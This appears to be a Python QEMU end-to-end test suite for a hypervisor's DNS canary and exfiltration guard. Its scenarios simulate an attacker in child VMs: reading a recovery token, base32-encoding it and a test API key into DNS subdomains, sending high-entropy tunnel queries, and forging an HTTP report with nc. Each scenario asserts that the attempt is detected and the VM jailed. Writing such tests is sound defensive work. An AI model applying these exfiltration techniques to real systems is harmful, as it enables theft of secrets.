#!/usr/bin/env python3
"""End-to-end QEMU test suite for Wave 3 DNS Canary & Exfiltration Guard.

Copyright (c) 2026 Chris Williams <chrisw@diosix.org>
SPDX-License-Identifier: MIT
"""

import base64
import json
import os
import pathlib
import socket
import subprocess
import sys
import threading
import time

sys.dont_write_bytecode = True

REPO = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / "scripts"))
from lib.swarm_harness import (  # noqa: E402
    ensure_host_ssh_key,
    pick_free_port,
    prepare_host_disk,
)

LOG_DIR = REPO / ".zig-cache/tripwire-w3-logs"
KERNEL = REPO / "zig-out/guest-riscv64/bin/vmdiosix"
STORAGE = REPO / "zig-out/storage.img"
HOST_GW = "10.0.2.2"
ALLOW_DOMAINS = ("alpinelinux.org", "cdn-check.com")
ANSWER_IP = "198.51.100.42"
TUNNEL_SUB = "k9m2p7q4r8t5v3w6x2y7z4a3b5c6d7e2f4g5h6j7k2"


def pick_free_udp_port():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]
    finally:
        s.close()


def parse_json_any(text):
    for raw in text.splitlines():
        s = raw.strip()
        if s.startswith("{") or s.startswith("["):
            return json.loads(s)
    raise AssertionError(f"No JSON payload in output: {text!r}")


def b64_nc_http_cmd(host, port, raw_req):
    b64 = base64.b64encode(raw_req.encode("utf-8")).decode("ascii")
    return (
        f"echo '{b64}' | base64 -d | "
        f"(busybox nc -w 3 {host} {port} || nc -w 3 {host} {port}) "
        "2>&1 || true"
    )


def detached_dns_query(domain, server_ip):
    inner = (
        f"dsx dns query {domain} --server {server_ip} --json "
        ">/dev/null 2>&1"
    )
    return f"(sleep 1; {inner}) >/dev/null 2>&1 </dev/null &"


def parse_wire_qname(data):
    pos = 12
    labels = []
    while pos < len(data):
        ln = data[pos]
        if ln == 0:
            pos += 1
            break
        if ln >= 0xC0 or pos + 1 + ln > len(data):
            return "", 0, len(data)
        labels.append(data[pos + 1 : pos + 1 + ln].decode("ascii", "replace"))
        pos += 1 + ln
    if pos + 4 > len(data):
        return "", 0, len(data)
    qtype = int.from_bytes(data[pos : pos + 2], "big")
    return ".".join(labels).rstrip(".").lower(), qtype, pos + 4


def is_allowed_zone(qname):
    for dom in ALLOW_DOMAINS:
        if qname == dom or qname.endswith("." + dom):
            return True
    return False


class MockUpstreamDnsServer:
    """Thread-safe mock upstream UDP DNS server on host loopback."""

    def __init__(self, port):
        self.port = port
        self.queries = []
        self.lock = threading.Lock()
        self.stop_ev = threading.Event()
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        self.sock.bind(("127.0.0.1", port))
        self.sock.settimeout(0.3)
        self.thr = threading.Thread(target=self._run, daemon=True)
        self.thr.start()

    def _build_reply(self, data):
        if len(data) < 12:
            return None
        qname, qtype, q_end = parse_wire_qname(data)
        if not qname:
            return None
        with self.lock:
            self.queries.append((qname, qtype))
        q_sec = data[12:q_end]
        tid = data[0:2]
        if is_allowed_zone(qname):
            if qtype == 1:
                hdr = tid + b"\x81\x80\x00\x01\x00\x01\x00\x00\x00\x00"
                rr = (
                    b"\xc0\x0c\x00\x01\x00\x01\x00\x00\x00\x3c\x00\x04"
                    + socket.inet_aton(ANSWER_IP)
                )
                return hdr + q_sec + rr
            hdr = tid + b"\x81\x80\x00\x01\x00\x00\x00\x00\x00\x00"
            return hdr + q_sec
        hdr = tid + b"\x81\x83\x00\x01\x00\x00\x00\x00\x00\x00"
        return hdr + q_sec

    def _run(self):
        while not self.stop_ev.is_set():
            try:
                data, addr = self.sock.recvfrom(2048)
            except TimeoutError:
                continue
            except OSError:
                break
            rep = self._build_reply(data)
            if rep is not None:
                try:
                    self.sock.sendto(rep, addr)
                except OSError:
                    pass

    def seen_substring(self, needle):
        low = needle.lower()
        with self.lock:
            return any(low in q for q, _ in self.queries)

    def shutdown(self):
        self.stop_ev.set()
        try:
            self.sock.close()
        except OSError:
            pass
        self.thr.join(timeout=2)


class VmRunner:
    """Manages a single riscv64 QEMU host running Diosix Swarm."""

    def __init__(self, tag, key_path, pub_b64):
        self.tag = tag
        self.ssh_port = pick_free_port()
        self.ssh_opts = [
            "-p",
            str(self.ssh_port),
            "-i",
            str(key_path),
            "-o",
            "IdentitiesOnly=yes",
            "-o",
            "StrictHostKeyChecking=no",
            "-o",
            "UserKnownHostsFile=/dev/null",
            "-o",
            "KexAlgorithms=mlkem768x25519-sha256",
            "-o",
            "LogLevel=ERROR",
            "-o",
            "ConnectTimeout=5",
        ]
        LOG_DIR.mkdir(parents=True, exist_ok=True)
        self.serial_log = LOG_DIR / f"{tag}-serial.log"
        self.qemu_err = LOG_DIR / f"{tag}-stderr.log"
        self.fmt, self.disk_path = prepare_host_disk(99, str(STORAGE))
        append_s = f"diosix.mode=dev diosix.ssh_pubkey={pub_b64}"
        fwd = f"tcp:127.0.0.1:{self.ssh_port}-:22"
        cmd = [
            "qemu-system-riscv64",
            "-nographic",
            "-machine",
            "virt",
            "-cpu",
            "rv64,h=true,smstateen=true,sstc=true,v=true",
            "-smp",
            "4",
            "-m",
            "2G",
            "-drive",
            f"file={self.disk_path},if=none,format={self.fmt},id=hd0",
            "-device",
            "virtio-blk-device,drive=hd0",
            "-serial",
            f"file:{self.serial_log}",
            "-append",
            append_s,
            "-bios",
            "none",
            "-kernel",
            str(KERNEL),
            "-netdev",
            f"user,id=net0,hostfwd={fwd}",
            "-device",
            "virtio-net-device,netdev=net0",
        ]
        self.err_f = open(self.qemu_err, "w")
        self.proc = subprocess.Popen(
            cmd,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=self.err_f,
        )

    def ssh(self, cmd, stdin_text=None, timeout=90):
        argv = ["ssh", *self.ssh_opts, "root@127.0.0.1", cmd]
        return subprocess.run(
            argv,
            input=stdin_text,
            text=True,
            capture_output=True,
            timeout=timeout,
        )

    def must_ssh(self, label, cmd, stdin_text=None, timeout=90):
        print(f"\n=== [{self.tag}] {label} ===", flush=True)
        r = self.ssh(cmd, stdin_text=stdin_text, timeout=timeout)
        if r.stdout.strip():
            print(r.stdout.strip(), flush=True)
        if r.stderr.strip():
            print(f"[stderr] {r.stderr.strip()}", flush=True)
        assert r.returncode == 0, f"{label} failed rc={r.returncode}"
        return r

    def wait_boot(self, timeout=120):
        deadline = time.time() + timeout
        while time.time() < deadline:
            if self.proc.poll() is not None:
                err_s = self.qemu_err.read_text(errors="replace")
                raise RuntimeError(f"QEMU exited early:\n{err_s}")
            if self.ssh("true", timeout=10).returncode == 0:
                return
            time.sleep(1)
        raise TimeoutError("Timed out waiting for QEMU SSH")

    def wait_child_ssh(self, vm_name, timeout=120):
        deadline = time.time() + timeout
        while time.time() < deadline:
            r = self.ssh(f"dsx ssh {vm_name} true", timeout=15)
            if r.returncode == 0:
                return
            time.sleep(2)
        raise TimeoutError(f"Child VM {vm_name} SSH not ready in {timeout}s")

    def child_map(self):
        st = parse_json_any(
            self.must_ssh("status", "dsx tripwire status --json").stdout
        )
        return {c["name"]: c for c in st["children"]}

    def stop(self):
        try:
            self.ssh("poweroff", timeout=5)
        except Exception:
            pass
        if self.proc.poll() is None:
            self.proc.terminate()
            try:
                self.proc.wait(timeout=10)
            except subprocess.TimeoutExpired:
                self.proc.kill()
        self.err_f.close()
        if os.path.exists(self.disk_path):
            os.unlink(self.disk_path)


def write_tripwire_cfg(vm, toml_body):
    b64 = base64.b64encode(toml_body.encode("utf-8")).decode("ascii")
    vm.must_ssh(
        "write /etc/diosix/tripwire.toml",
        f"echo '{b64}' | base64 -d > /etc/diosix/tripwire.toml",
    )


def wait_for_event(vm, kind, child_cid, timeout=20):
    deadline = time.time() + timeout
    while time.time() < deadline:
        vm.ssh("dsx tripwire poll >/dev/null 2>&1 || true", timeout=15)
        ev = parse_json_any(
            vm.ssh("dsx tripwire events --json", timeout=15).stdout
        )
        assert ev["chain_valid"], "SHA-384 ledger chain invalid!"
        hits = [
            e
            for e in ev["events"]
            if e["kind"] == kind and e["child_cid"] == child_cid
        ]
        if hits:
            return hits[-1], ev
        time.sleep(1)
    raise AssertionError(f"Expected event kind={kind} for cid={child_cid}")


def parse_env_var(env_text, key):
    for raw in env_text.splitlines():
        if raw.startswith(key + "="):
            return raw.split("=", 1)[1].strip()
    raise AssertionError(f"Missing {key} in env: {env_text!r}")


def scenario1_cluster_allowlist_and_drop(vm, mock_dns, uport):
    dns_st = parse_json_any(
        vm.must_ssh("dns status", "dsx dns status --json").stdout
    )
    assert dns_st["daemon_running"] is True, dns_st
    assert dns_st["upstream"] == f"{HOST_GW}:{uport}", dns_st

    vm.must_ssh(
        "spawn local-vm",
        "dsx run diosix-node --name local-vm --ram 128M --net local --leaf",
    )
    vm.must_ssh(
        "spawn wan-vm",
        "dsx run diosix-node --name wan-vm --ram 128M --net wan --leaf",
    )
    vm.wait_child_ssh("local-vm", timeout=120)
    vm.wait_child_ssh("wan-vm", timeout=120)
    cmap = vm.child_map()
    local_cid = cmap["local-vm"]["cid"]
    wan_cid = cmap["wan-vm"]["cid"]

    rc = vm.must_ssh(
        "check local-vm resolv.conf", "dsx ssh local-vm 'cat /etc/resolv.conf'"
    ).stdout
    assert "nameserver 10.0.3.1" in rc, rc

    q_udp = parse_json_any(
        vm.must_ssh(
            "local-vm UDP diosix-parent",
            "dsx ssh local-vm 'dsx dns query diosix-parent "
            "--server 10.0.3.1 --json'",
        ).stdout
    )
    assert q_udp["rcode"] == 0 and q_udp["ip"] == "10.0.3.1", q_udp

    q_tcp = parse_json_any(
        vm.must_ssh(
            "local-vm TCP diosix-parent",
            "dsx ssh local-vm 'dsx dns query diosix-parent "
            "--server 10.0.3.1 --tcp --json'",
        ).stdout
    )
    assert q_tcp["rcode"] == 0 and q_tcp["ip"] == "10.0.3.1", q_tcp

    q_aaaa = parse_json_any(
        vm.must_ssh(
            "local-vm AAAA NODATA",
            "dsx ssh local-vm 'dsx dns query diosix-parent "
            "--server 10.0.3.1 --type AAAA --json'",
        ).stdout
    )
    assert q_aaaa["rcode"] == 0 and q_aaaa["answers"] == 0, q_aaaa

    q_loc_ext = parse_json_any(
        vm.must_ssh(
            "local-vm external REFUSED",
            "dsx ssh local-vm 'dsx dns query dl-cdn.alpinelinux.org --json'",
        ).stdout
    )
    assert q_loc_ext["rcode"] == 5, q_loc_ext
    ev0 = parse_json_any(
        vm.must_ssh("events empty after local", "dsx tripwire events --json")
        .stdout
    )
    assert ev0["events"] == [], ev0

    al_r = parse_json_any(
        vm.must_ssh(
            "allow wan-vm zones",
            "dsx dns allow wan-vm alpinelinux.org,cdn-check.com --json",
        ).stdout
    )
    assert al_r["ok"] is True, al_r

    q_wan_ok = parse_json_any(
        vm.must_ssh(
            "wan-vm allowed resolve",
            "dsx ssh wan-vm 'dsx dns query dl-cdn.alpinelinux.org --json'",
        ).stdout
    )
    assert q_wan_ok["rcode"] == 0 and q_wan_ok["ip"] == ANSWER_IP, q_wan_ok

    q_wan_bad = parse_json_any(
        vm.must_ssh(
            "wan-vm unallowed REFUSED",
            "dsx ssh wan-vm 'dsx dns query c2.unallowed.org --json'",
        ).stdout
    )
    assert q_wan_bad["rcode"] == 5, q_wan_bad
    ev_pol, _ = wait_for_event(vm, "dns_policy_violation", wan_cid, timeout=20)
    assert ev_pol["contained"] is False, ev_pol
    assert vm.child_map()["wan-vm"]["mode"] == "normal"
    assert not mock_dns.seen_substring("c2.unallowed.org")

    bypass = vm.ssh(
        "dsx ssh wan-vm 'dsx dns query dl-cdn.alpinelinux.org "
        "--server 10.0.2.3 --json'",
        timeout=20,
    )
    assert bypass.returncode != 0, f"Bypass to 10.0.2.3 passed: {bypass.stdout}"
    return local_cid, wan_cid


def scenario2_canary_domains(vm, mock_dns, local_cid):
    env_txt = vm.must_ssh(
        "read local-vm .parent_recovery.env",
        "dsx ssh local-vm 'cat /etc/diosix/.parent_recovery.env'",
    ).stdout
    vault_host = parse_env_var(env_txt, "DIOSIX_RECOVERY_VAULT_HOST")
    assert vault_host.endswith(".canary.diosix.internal"), vault_host

    add_r = parse_json_any(
        vm.must_ssh(
            "add custom canary domain",
            "dsx dns canary --add secrets.corp.internal --json",
        ).stdout
    )
    assert add_r["ok"] is True, add_r
    can_list = parse_json_any(
        vm.must_ssh("list canary domains", "dsx dns canary --list --json")
        .stdout
    )
    assert "secrets.corp.internal" in can_list["canaries"], can_list

    trig_bg = detached_dns_query(vault_host, "10.0.3.1")
    vm.must_ssh(
        "local-vm queries recovery vault canary",
        f"dsx ssh local-vm {subprocess.list2cmdline([trig_bg])}",
    )
    ev2, _ = wait_for_event(vm, "dns_canary_hit", local_cid, timeout=20)
    assert ev2["contained"] is True, ev2
    assert ev2["snapshot"].endswith(".snap"), ev2
    assert vm.child_map()["local-vm"]["mode"] == "jail"
    assert not mock_dns.seen_substring(vault_host)
    vm.must_ssh("stop local-vm", "dsx stop local-vm")

    vm.must_ssh(
        "spawn canary-vm",
        "dsx run diosix-node --name canary-vm --ram 128M --net local --leaf",
    )
    vm.wait_child_ssh("canary-vm", timeout=120)
    can_cid = vm.child_map()["canary-vm"]["cid"]
    trig2_bg = detached_dns_query("api.secrets.corp.internal", "10.0.3.1")
    vm.must_ssh(
        "canary-vm queries custom canary",
        f"dsx ssh canary-vm {subprocess.list2cmdline([trig2_bg])}",
    )
    ev2b, _ = wait_for_event(vm, "dns_canary_hit", can_cid, timeout=20)
    assert ev2b["contained"] is True, ev2b
    assert vm.child_map()["canary-vm"]["mode"] == "jail"
    assert not mock_dns.seen_substring("secrets.corp.internal")
    vm.must_ssh("stop canary-vm", "dsx stop canary-vm")


def scenario3_secret_exfil_in_qname(vm, mock_dns, wan_cid):
    vm.must_ssh(
        "seed >24B ASCII llm.secret on parent",
        "dsx agent set-key --provider openrouter "
        "--key sk-or-v1-testsecretkey1234567890abcdef --no-probe --json",
    )
    vm.must_ssh(
        "spawn exfil-llm",
        "dsx run diosix-node --name exfil-llm --ram 128M --net wan --leaf",
    )
    vm.wait_child_ssh("exfil-llm", timeout=120)
    llm_cid = vm.child_map()["exfil-llm"]["cid"]
    vm.must_ssh(
        "allow exfil-llm zone",
        "dsx dns allow exfil-llm cdn-check.com --json",
    )
    llm_b32 = (
        base64.b32encode(b"sk-or-v1-testsecretkey12345")
        .decode("ascii")
        .lower()
        .rstrip("=")
    )
    llm_bg = detached_dns_query(f"{llm_b32}.cdn-check.com", "10.0.3.1")
    vm.must_ssh(
        "exfil-llm >24B base32 llm.secret query",
        f"dsx ssh exfil-llm {subprocess.list2cmdline([llm_bg])}",
    )
    ev_llm, _ = wait_for_event(vm, "dns_secret_exfil", llm_cid, timeout=20)
    assert ev_llm["contained"] is True, ev_llm
    assert not mock_dns.seen_substring(llm_b32)
    vm.must_ssh("stop exfil-llm", "dsx stop exfil-llm")

    env_txt = vm.must_ssh(
        "read wan-vm .parent_recovery.env",
        "dsx ssh wan-vm 'cat /etc/diosix/.parent_recovery.env'",
    ).stdout
    tok = parse_env_var(env_txt, "DIOSIX_PARENT_RECOVERY_TOKEN")
    b32 = base64.b32encode(tok.encode("ascii")).decode("ascii").lower()
    b32 = b32.rstrip("=")
    mid = len(b32) // 2
    p1, p2 = b32[:mid], b32[mid:]
    exfil_q = f"{p1}.{p2}.cdn-check.com"

    trig_bg = detached_dns_query(exfil_q, "10.0.3.1")
    vm.must_ssh(
        "wan-vm base32 secret exfil query",
        f"dsx ssh wan-vm {subprocess.list2cmdline([trig_bg])}",
    )
    ev3, _ = wait_for_event(vm, "dns_secret_exfil", wan_cid, timeout=20)
    assert ev3["contained"] is True, ev3
    assert vm.child_map()["wan-vm"]["mode"] == "jail"
    assert not mock_dns.seen_substring(p1)
    vm.must_ssh("stop wan-vm", "dsx stop wan-vm")


def scenario4_entropy_tunnel_and_ocsf(vm, mock_dns):
    vm.must_ssh(
        "spawn tunnel-vm",
        "dsx run diosix-node --name tunnel-vm --ram 128M --net wan --leaf",
    )
    vm.wait_child_ssh("tunnel-vm", timeout=120)
    tun_cid = vm.child_map()["tunnel-vm"]["cid"]
    vm.must_ssh(
        "allow tunnel-vm zones",
        "dsx dns allow tunnel-vm alpinelinux.org,cdn-check.com --json",
    )
    ok_r = parse_json_any(
        vm.must_ssh(
            "tunnel-vm benign resolve",
            "dsx ssh tunnel-vm 'dsx dns query dl-cdn.alpinelinux.org --json'",
        ).stdout
    )
    assert ok_r["rcode"] == 0 and ok_r["ip"] == ANSWER_IP, ok_r

    trig_bg = detached_dns_query(f"{TUNNEL_SUB}.cdn-check.com", "10.0.3.1")
    vm.must_ssh(
        "tunnel-vm high-entropy query",
        f"dsx ssh tunnel-vm {subprocess.list2cmdline([trig_bg])}",
    )
    ev4, _ = wait_for_event(vm, "dns_tunneling_detected", tun_cid, timeout=20)
    assert ev4["contained"] is True, ev4
    assert vm.child_map()["tunnel-vm"]["mode"] == "jail"
    assert not mock_dns.seen_substring("k9m2p7q4r8t5")

    siem_r = parse_json_any(
        vm.must_ssh(
            "flush wave3 OCSF SIEM file",
            "dsx tripwire siem --ocsf-out /var/log/w3.ocsf.jsonl "
            "--all --no-cursor --json",
        ).stdout
    )
    assert siem_r["ocsf_sent"] >= 4, siem_r
    ocsf = vm.must_ssh("read w3 OCSF", "cat /var/log/w3.ocsf.jsonl").stdout
    for tid in ("T1552.001", "T1048.003", "T1071.004", "AML.T0057"):
        assert tid in ocsf, f"Missing {tid} in {ocsf}"
    vm.must_ssh("stop tunnel-vm", "dsx stop tunnel-vm")


def assert_default_dns_tunnel_non_jail(vm, uport):
    write_tripwire_cfg(
        vm,
        "[ids]\negress_spike_kb = 102400\nheartbeat_timeout_sec = 600\n"
        "[dns]\n"
        f'dns_upstream = "{HOST_GW}:{uport}"\n'
        "dns_max_label_len = 36\n"
        "dns_max_sub_bytes = 52\n"
        "dns_max_distinct_subs_per_min = 15\n"
        "auto_jail_dns_canary = true\n"
        "auto_jail_dns_policy = false\n",
    )
    vm.must_ssh(
        "spawn tun-def-vm",
        "dsx run diosix-node --name tun-def-vm --ram 128M --net wan --leaf",
    )
    vm.wait_child_ssh("tun-def-vm", timeout=120)
    def_cid = vm.child_map()["tun-def-vm"]["cid"]
    vm.must_ssh(
        "allow tun-def-vm zone",
        "dsx dns allow tun-def-vm cdn-check.com --json",
    )
    q1 = detached_dns_query(f"{TUNNEL_SUB}.cdn-check.com", "10.0.3.1")
    vm.must_ssh(
        "tun-def-vm 1st high-entropy query (default non-jail)",
        f"dsx ssh tun-def-vm {subprocess.list2cmdline([q1])}",
    )
    ev_def, _ = wait_for_event(vm, "dns_tunneling_detected", def_cid, timeout=20)
    assert ev_def["contained"] is False, ev_def
    assert vm.child_map()["tun-def-vm"]["mode"] == "normal"

    for pfx in (
        "m2p7q4r8t5v2w6z9x3c7b4n8j5f2h9k7a1",
        "p7q4r8t5v2w6z9x3c7b4n8j5f2h9k7b2c3",
    ):
        q_bg = detached_dns_query(f"{pfx}.cdn-check.com", "10.0.3.1")
        vm.must_ssh(
            "tun-def-vm sustained tunnel hit",
            f"dsx ssh tun-def-vm {subprocess.list2cmdline([q_bg])}",
        )
        time.sleep(1)
    deadline = time.time() + 15
    while time.time() < deadline:
        if vm.child_map()["tun-def-vm"]["mode"] == "jail":
            break
        time.sleep(1)
    else:
        raise AssertionError("tun-def-vm did not escalate after 3 tunnel hits")
    vm.must_ssh("stop tun-def-vm", "dsx stop tun-def-vm")


def scenario5_router_dns_guard_ceiling(vm):
    vm.must_ssh(
        "spawn dns-router",
        "dsx run diosix-node --name dns-router --ram 128M "
        "--net router --leaf",
    )
    vm.must_ssh(
        "spawn chained-dns",
        "dsx run diosix-node --name chained-dns --ram 128M --net local --leaf",
    )
    vm.must_ssh(
        "spawn benign-sib",
        "dsx run diosix-node --name benign-sib --ram 128M --net local --leaf",
    )
    vm.wait_child_ssh("dns-router", timeout=120)
    vm.wait_child_ssh("chained-dns", timeout=120)
    vm.wait_child_ssh("benign-sib", timeout=120)

    vm.must_ssh(
        "chain chained-dns via dns-router",
        "dsx net route chained-dns --via dns-router",
    )
    r_st = parse_json_any(
        vm.must_ssh(
            "router dns status",
            "dsx ssh dns-router 'dsx dns status --json'",
        ).stdout
    )
    assert r_st["daemon_running"] is True, r_st

    cmap = vm.child_map()
    rtr_cid = cmap["dns-router"]["cid"]
    ch_cid = cmap["chained-dns"]["cid"]
    bn_cid = cmap["benign-sib"]["cid"]

    forged = json.dumps(
        {
            "offender_cid": bn_cid,
            "kind": "dns_canary_hit",
            "qname": "parent-vault.diosix.internal",
            "detail": "forged",
        }
    )
    forge_req = (
        f"POST /v1/tripwire/dns-report HTTP/1.1\r\n"
        f"Host: diosix-parent:8080\r\n"
        f"Content-Type: application/json\r\n"
        f"Content-Length: {len(forged)}\r\nConnection: close\r\n\r\n"
        f"{forged}"
    )
    forge_cmd = b64_nc_http_cmd("diosix-parent", 8080, forge_req)
    fr = vm.must_ssh(
        "forged dns-report ceiling attempt",
        f"dsx ssh dns-router {subprocess.list2cmdline([forge_cmd])}",
    )
    assert "403" in fr.stdout and "dns_ceiling_denied" in fr.stdout, fr.stdout
    assert vm.child_map()["benign-sib"]["mode"] == "normal"

    for extra_flag in ("", " --tcp"):
        direct_bypass = vm.ssh(
            "dsx ssh chained-dns 'dsx dns query dl-cdn.alpinelinux.org "
            f"--server 10.0.3.1{extra_flag} --json'",
            timeout=20,
        )
        assert direct_bypass.returncode != 0, (
            f"Chained VM bypassed dns-router to 10.0.3.1{extra_flag}: "
            f"{direct_bypass.stdout}"
        )

    trap_bg = detached_dns_query(
        "parent-vault.diosix.internal", f"10.0.3.{rtr_cid}"
    )
    vm.must_ssh(
        "chained-dns hits router DNS canary",
        f"dsx ssh chained-dns {subprocess.list2cmdline([trap_bg])}",
    )
    ev5, final_ev = wait_for_event(vm, "dns_canary_hit", ch_cid, timeout=20)
    assert ev5["source_tier"] == "service_vm", ev5
    assert ev5["contained"] is True, ev5
    cmap_end = vm.child_map()
    assert cmap_end["chained-dns"]["mode"] == "jail", cmap_end
    assert cmap_end["dns-router"]["mode"] == "normal", cmap_end
    assert cmap_end["benign-sib"]["mode"] == "normal", cmap_end
    assert final_ev["chain_valid"] is True, final_ev


def run_suite():
    if not KERNEL.exists() or not STORAGE.exists():
        raise FileNotFoundError(
            "Build Swarm image first: ./scripts/build.sh -Dedition=swarm"
        )

    uport = pick_free_udp_port()
    mock_dns = MockUpstreamDnsServer(uport)
    key_path, pub_b64 = ensure_host_ssh_key()
    vm = VmRunner("w3-host", key_path, pub_b64)

    try:
        vm.wait_boot(timeout=120)
        write_tripwire_cfg(
            vm,
            "[ids]\negress_spike_kb = 102400\nheartbeat_timeout_sec = 600\n"
            "[dns]\n"
            f'dns_upstream = "{HOST_GW}:{uport}"\n'
            "dns_max_label_len = 36\n"
            "dns_max_sub_bytes = 52\n"
            "dns_max_distinct_subs_per_min = 15\n"
            "auto_jail_dns_canary = true\n"
            "auto_jail_dns_tunnel = true\n"
            "auto_jail_dns_policy = false\n",
        )
        local_cid, wan_cid = scenario1_cluster_allowlist_and_drop(
            vm, mock_dns, uport
        )
        scenario2_canary_domains(vm, mock_dns, local_cid)
        scenario3_secret_exfil_in_qname(vm, mock_dns, wan_cid)
        scenario4_entropy_tunnel_and_ocsf(vm, mock_dns)
        assert_default_dns_tunnel_non_jail(vm, uport)
        scenario5_router_dns_guard_ceiling(vm)
        print("\nALL 5 WAVE 3 DNS CANARY & EXFIL GUARD SCENARIOS PASSED!")
    finally:
        vm.stop()
        mock_dns.shutdown()


if __name__ == "__main__":
    run_suite()
